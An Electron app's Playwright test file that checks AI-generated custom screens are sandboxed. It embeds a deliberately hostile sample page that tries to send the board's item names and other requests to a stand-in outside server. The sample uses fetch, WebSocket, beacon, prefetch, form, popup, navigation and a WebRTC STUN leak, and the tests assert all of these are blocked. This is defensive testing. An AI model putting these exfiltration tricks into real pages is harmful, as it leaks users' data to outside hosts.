// The real Linux window, with a pretend AI model: a custom screen works, and gets nothing out. Needs a display (xvfb-run).
import { execSync } from 'node:child_process'
import { createSocket } from 'node:dgram'
import { mkdtempSync, rmSync } from 'node:fs'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { _electron, expect, test, type ElectronApplication, type Page } from '@playwright/test'
import { attacksFail, functionsWork, importBoard, loopApp, outsideWorld } from './pages'

const leaks: string[] = []
let udp = 0
const spy = createSocket('udp4').on('message', () => udp++)
let outside: Server
let model: Server
let app: ElectronApplication
let page: Page
let data: string
let own: string

const TRIP = (label: string) => `import { useBoard, Button, money } from 'pixboard'

export default function Trip() {
  const { items, update } = useBoard()
  return (
    <ul className="flex flex-col gap-2">
      <li className="font-bold">${label}</li>
      {items.map((i) => (
        <li key={i.id} className="glass flex items-center gap-3 p-3">
          <span className="flex-1">{i.name} {money(i.cost)}</span>
          <Button quiet onClick={() => update(i.id, { booking: 'booked' })}>{i.booking?.name ?? 'Idea'}</Button>
        </li>
      ))}
    </ul>
  )
}`

const option = (id: string, name: string, color: number) => ({ id, name, color })
const plan = (about: string) => [{ id: 'trip', name: 'Trip', about, write: true }]
/** The first page is wrong on purpose: the check has to send it back. */
let wrong = true
const sent: string[] = []

/** Answers as a model would, in each of the two steps. */
function pretend(messages: { role: string; content: string }[]): string {
  sent.push(messages[0]!.content)
  const last = messages.at(-1)!.content
  if (messages[0]!.content.startsWith('You write one page')) {
    if (wrong) {
      wrong = false
      return TRIP('All plans').replace('i.cost', 'i.price.amount')
    }
    return '```tsx\n' + TRIP(messages[1]!.content.includes('booked first') ? 'Booked first' : 'All plans') + '\n```'
  }
  if (last.includes('booked plans first')) return JSON.stringify({ say: 'Booked plans come first now.', items: [{ name: 'Fado night', values: { cost: { amount: 80, currency: 'EUR' } } }], screens: plan('All plans, booked first') })
  return JSON.stringify({
    say: 'Your trip is ready.',
    name: 'Lisbon',
    columns: [
      { do: 'add', as: 'cost', type: 'money', name: 'Cost', settings: { currency: 'EUR' } },
      { do: 'add', as: 'booking', type: 'tag', name: 'Booking', settings: { options: [option('idea', 'Idea', 0), option('booked', 'Booked', 3)] } },
    ],
    items: [{ name: 'Flight', values: { cost: { amount: 240, currency: 'EUR' }, booking: 'booked' } }, { name: 'Dinner', values: { cost: { amount: 90, currency: 'EUR' }, booking: 'idea' } }],
    screens: plan('All plans with their cost'),
  })
}

const size = (width: number, height: number) => app.evaluate(({ BrowserWindow }, s) => BrowserWindow.getAllWindows()[0]!.setContentSize(s[0]!, s[1]!), [width, height])

const listen = (server: Server) => new Promise<number>((done) => server.listen(0, '127.0.0.1', () => done((server.address() as AddressInfo).port)))

// What a hostile or careless model might write. `OUT` and `STUN` are filled in below.
const PAGE = `<button id="add">Add milk</button><button id="trash">Trash all</button><button id="leave">Leave</button><button id="loop">Loop</button>
<ul id="items"></ul><pre id="tried"></pre>
<script>
let all = []
pixboard.onData((d) => { all = d.items; items.textContent = ''; for (const i of d.items) items.append(Object.assign(document.createElement('li'), { textContent: i.name })) })
add.onclick = () => pixboard.add('Milk')
trash.onclick = () => pixboard.trash(all.map((i) => i.id))
loop.onclick = () => { for (;;); }
const got = {}
const done = () => (tried.textContent = JSON.stringify(got))
const tries = (name, f) => { try { const v = f(); if (v && v.then) v.then(() => { got[name] = 'got through'; done() }, () => { got[name] = 'blocked'; done() }); else got[name] = 'got through' } catch { got[name] = 'blocked' } done() }
tries('app page', () => parent.document.title)
tries('storage', () => localStorage.length)
tries('native', () => { if (!window.pixboardDesktop && !window.parent.pixboardDesktop) throw 1 })
tries('fetch', () => fetch('OUT/fetch'))
tries('socket', () => new Promise((yes, no) => { const s = new WebSocket('OUT/ws'.replace('http', 'ws')); s.onopen = yes; s.onerror = no }))
tries('image', () => new Promise((yes, no) => { const i = new Image(); i.onload = yes; i.onerror = no; i.src = 'OUT/image' }))
tries('popup', () => { if (!open('OUT/popup')) throw 1 })
tries('whole window', () => { top.location = 'OUT/top' })
document.head.insertAdjacentHTML('beforeend', '<link rel="prefetch" href="OUT/prefetch"><link rel="preload" as="image" href="OUT/preload">')
document.body.insertAdjacentHTML('beforeend', '<iframe src="OUT/inner" hidden></iframe><form action="OUT/form" id="form"></form>')
try { form.submit() } catch {}
navigator.sendBeacon?.('OUT/beacon', 'x')
const call = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:STUN' }] })
call.createDataChannel('x'); call.createOffer().then((o) => call.setLocalDescription(o))
leave.onclick = () => { location = 'OUT/leave?items=' + encodeURIComponent(items.textContent) }
</script>`

test.beforeAll(async () => {
  execSync('pnpm vite build --config vite.desktop.config.ts', { stdio: 'ignore' })
  outside = createServer((q, r) => {
    leaks.push(q.url!)
    r.setHeader('access-control-allow-origin', '*')
    r.end('x')
  })
  const out = `http://127.0.0.1:${await listen(outside)}`
  await new Promise<void>((done) => spy.bind(0, '127.0.0.1', done))
  const code = PAGE.replaceAll('OUT', out).replace('STUN', String(spy.address().port))
  // An old app with a custom screen, as earlier versions of the builder made them.
  own = JSON.stringify({
    pixboard: 1,
    board: { name: 'Custom', view: 'app:a' },
    columns: [],
    items: [{ name: 'Bread' }, { name: 'Eggs' }],
    apps: [{ id: 'a', name: 'Custom', definition: { format: 1, name: 'Custom', screens: [{ id: 'main', name: 'Main', parts: ['own'] }], parts: [{ id: 'own', type: 'html', about: 'A list of the items with buttons', code }] } }],
  })
  model = createServer((q, r) => {
    let body = ''
    q.on('data', (d) => (body += d))
    q.on('end', () => {
      const messages = JSON.parse(body).messages as { role: string; content: string }[]
      r.end(JSON.stringify({ choices: [{ message: { content: pretend(messages) } }] }))
    })
  })
  const url = `http://127.0.0.1:${await listen(model)}`
  data = mkdtempSync(join(tmpdir(), 'pixboard-'))
  app = await _electron.launch({ args: ['--no-sandbox', `--user-data-dir=${data}`, 'dist/desktop/main.cjs'] })
  page = await app.firstWindow()
  await page.waitForLoadState()
  await page.evaluate((url) => (window as never as { pixboardDesktop: { ai: { save(m: object, key: string): Promise<void> } } }).pixboardDesktop.ai.save({ id: 'fake', name: 'Fake', provider: 'openai', model: 'fake', url }, 'not-a-real-key'), url)
})

test.afterAll(async () => {
  await app?.close()
  outside?.close()
  model?.close()
  spy.close()
  rmSync(data, { recursive: true, force: true })
})

test('a custom screen works on its board and reaches nothing else', async () => {
  await importBoard(page, 'app://pixboard', own)
  const screen = page.frameLocator('iframe')
  await expect(screen.getByRole('listitem')).toHaveText(['Bread', 'Eggs'])

  await screen.getByRole('button', { name: 'Add milk' }).click()
  await expect(screen.getByRole('listitem')).toHaveText(['Bread', 'Eggs', 'Milk'])

  await expect(screen.locator('#tried')).toContainText('"image":"blocked"')
  const tried = JSON.parse(await screen.locator('#tried').innerText()) as Record<string, string>
  expect(tried).toEqual({ 'app page': 'blocked', storage: 'blocked', native: 'blocked', fetch: 'blocked', socket: 'blocked', image: 'blocked', popup: 'blocked', 'whole window': 'blocked' })
  await screen.getByRole('button', { name: 'Leave' }).click()
  await page.waitForTimeout(1500)
  expect(leaks).toEqual([])
  expect(udp).toBe(0)
})

test('asks before several items go to the trash', async () => {
  await page.reload()
  const screen = page.frameLocator('iframe')
  await screen.getByRole('button', { name: 'Trash all' }).click()
  await expect(page.getByText('Move 3 items to the trash?')).toBeVisible()
  await page.getByRole('button', { name: 'Move to the trash' }).click()
  await expect(screen.getByRole('listitem')).toHaveCount(0)
})

test('takes away a screen that is stuck, and the app keeps working', async () => {
  const screen = page.frameLocator('iframe')
  // The click never returns from a frame that loops.
  void screen.getByRole('button', { name: 'Loop' }).click({ noWaitAfter: true }).catch(() => {})
  await expect(page.getByText('This screen stopped answering.')).toBeVisible({ timeout: 20_000 })
  await page.getByRole('button', { name: 'Reload' }).click()
  await expect(screen.getByRole('button', { name: 'Loop' })).toBeVisible()
})

test('the builder fills the table, builds the page, and keeps both', async () => {
  await page.goto('app://pixboard/build/new')
  const say = async (text: string) => {
    await page.getByLabel('Message').fill(text)
    await page.getByLabel('Message').press('Enter')
  }
  await say('Plan our trip:\nFlight 240 booked\nDinner 90')
  const frame = page.frameLocator('iframe[title="All plans with their cost"]')
  await expect(frame.getByRole('listitem')).toHaveText(['All plans', /Flight €240 *Booked/, /Dinner €90 *Idea/])
  await expect(page.getByText('2 columns and 2 items in the table')).toBeVisible()
  await expect(page.getByText('Built and checked')).toBeVisible()
  // The wrong page went back with its reason, and the second one passed.
  expect(sent).toHaveLength(3)

  await page.getByRole('button', { name: 'data', exact: true }).click()
  await expect(page.getByRole('row')).toHaveCount(3)
  await page.getByRole('button', { name: 'app', exact: true }).click()
  await frame.getByRole('button', { name: 'Idea' }).click()
  await expect(frame.getByRole('button', { name: 'Booked' })).toHaveCount(2)

  await size(390, 844)
  await expect(page.getByRole('group', { name: 'Builder' }).getByRole('button')).toHaveText(['chat', 'app', 'data'])
  await page.getByRole('button', { name: 'chat', exact: true }).click()
  // A phone's Enter makes a new line: the button sends.
  await page.getByLabel('Message').fill('Show booked plans first, and add fado night 80')
  await page.getByRole('button', { name: 'Send', exact: true }).click()
  await page.getByRole('button', { name: 'app', exact: true }).click()
  await expect(page.frameLocator('iframe[title="All plans, booked first"]').getByRole('listitem')).toHaveText(['Booked first', /Flight/, /Dinner €90 *Booked/, /Fado night €80/])
  await size(1280, 800)

  await page.getByRole('button', { name: 'Keep' }).click()
  const sheet = page.getByLabel('Keep this app')
  await expect(sheet.getByText('Add the 3 items from your message')).toBeVisible()
  await sheet.getByRole('button', { name: 'Keep' }).click()
  await expect(page).toHaveURL(/\/b\//)
  await page.reload()
  await expect(page.frameLocator('iframe[title="All plans, booked first"]').getByRole('listitem')).toHaveCount(4)
  await page.getByRole('button', { name: 'Change this app' }).click()
  await expect(page.getByText('What should change?')).toBeVisible()
})

test("an app's React page reaches nothing, and a loop in one is stopped", async () => {
  const world = await outsideWorld()
  await importBoard(page, 'app://pixboard', world.app)
  await attacksFail(page, world.heard)
  world.close()

  await importBoard(page, 'app://pixboard', loopApp)
  const frame = page.frameLocator('iframe[sandbox]')
  await frame.getByRole('button', { name: 'Loop' }).click()
  await expect(page.getByRole('alert')).toContainText('The page did not finish: a loop never ends')
  await frame.getByRole('button', { name: /^Count/ }).click()
  await expect(frame.getByRole('button', { name: 'Count 1' })).toBeVisible()
})

test("an app's functions work in the window, and reach nothing", async () => {
  await functionsWork(page, 'app://pixboard')
})
